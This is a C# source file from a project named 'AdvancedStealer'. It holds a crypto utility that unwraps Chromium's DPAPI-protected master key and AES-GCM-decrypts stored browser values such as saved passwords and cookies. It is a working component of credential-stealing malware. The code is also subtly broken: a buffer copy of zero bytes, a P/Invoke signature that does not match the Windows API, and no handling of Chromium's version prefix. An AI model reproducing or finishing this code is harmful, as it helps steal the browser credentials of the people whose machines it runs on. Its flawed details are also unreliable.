using System;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Linq;

namespace AdvancedStealer.Utils
{
    public static class Crypto
    {
        [DllImport("crypt32.dll", SetLastError = true, ExactSpelling = true, CharSet = CharSet.Auto)]
        private static extern bool CryptUnprotectData(IntPtr pDataIn, IntPtr ppszDataDescr, IntPtr pDataOut, ref uint pdwData, IntPtr ppszOutDesc, IntPtr pOptionalInfo, IntPtr cryptstr);

        public static byte[] DecryptMasterKey(string encryptedKeyBase64)
        {
            try
            {
                byte[] encryptedKey = Convert.FromBase64String(encryptedKeyBase64);
                // O prefixo "DPAPI" ocupa os primeiros 5 bytes
                byte[] masterKey = new byte[encryptedKey.Length - 5];
                Array.Copy(encryptedKey, 5, masterKey, 0, masterKey.Length);
                return Unprotect(masterKey);
            }
            catch { return null; }
        }

        private static byte[] Unprotect(byte[] data)
        {
            IntPtr dataIn = Marshal.AllocHGlobal(data.Length);
            Marshal.Copy(data, 0, dataIn, 0);
            uint dataOutLen = 0;

            // Primeira chamada para obter o tamanho do buffer de saída
            CryptUnprotectData(dataIn, IntPtr.Zero, IntPtr.Zero, ref dataOutLen, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);

            IntPtr dataOut = Marshal.AllocHGlobal((int)dataOutLen);
            if (CryptUnprotectData(dataIn, IntPtr.Zero, dataOut, ref dataOutLen, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero))
            {
                byte[] decrypted = new byte[dataOutLen];
                Marshal.Copy(dataOut, decrypted, 0, (int)dataOutLen);
                return decrypted;
            }
            return null;
        }

        public static string DecryptValue(byte[] encryptedData, byte[] masterKey)
        {
            try
            {
                // Estrutura Chromium: [Nonce 12 bytes][Ciphertext][Tag 16 bytes]
                byte[] nonce = encryptedData.Take(12).ToArray();
                byte[] ciphertextAndTag = encryptedData.Skip(12).ToArray();
                
                byte[] ciphertext = ciphertextAndTag.Take(ciphertextAndTag.Length - 16).ToArray();
                byte[] tag = ciphertextAndTag.Skip(ciphertextAndTag.Length - 16).ToArray();

                using (AesGcm aesGcm = new AesGcm(masterKey))
                {
                    byte[] plaintextBytes = new byte[ciphertext.Length];
                    aesGcm.Decrypt(nonce, ciphertext, tag, plaintextBytes);
                    return Encoding.UTF8.GetString(plaintextBytes);
                }
            }
            catch { return "Decryption Error"; }
        }
    }
}
